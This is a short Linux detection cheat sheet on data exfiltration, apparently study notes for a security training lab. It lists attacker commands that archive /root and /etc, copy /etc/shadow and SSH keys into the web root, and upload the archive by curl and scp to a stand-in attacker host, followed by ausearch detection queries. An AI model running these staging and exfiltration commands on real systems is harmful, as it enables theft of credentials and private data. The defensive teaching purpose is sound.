# Exfiltration - Data Theft Detection

## Common Methods

### Archive Before Transfer
```bash
tar czf dump.tar.gz /root /etc/
zip -r sensitive.zip /home/*/
7z a secrets.7z /var/www/html
```

### Data Staging
```bash
# Copy to accessible location
cp /etc/shadow /var/www/html/
cp -r /home/user/.ssh /tmp/keys/

# Change permissions
chmod 644 /var/www/html/shadow
```

### Transfer Methods

```bash
# Via curl
curl -F "file=@dump.tar.gz" https://attacker.thm/upload

# Via scp (during SSH session)
scp dump.tar.gz attacker@c2:~

# Via web shell
POST /upload.php with file=dump.tar.gz

# Via alternative channels
scp, sftp, ftp, smb, http, https, dns, icmp
```

## Detection

### Process Logs
```bash
ausearch -i -x tar
ausearch -i -x zip
ausearch -i -x scp
ausearch -i -x curl

# Look for /root, /etc/ paths being accessed
```

### Network Traffic
```bash
# Large outbound transfers
# To suspicious IPs or domains
# On unusual ports
```

### File Events
```bash
# Archive creation in /tmp
ausearch -i -x tar -f /tmp/

# Permission changes on sensitive files
ausearch -i -f /etc/passwd
```

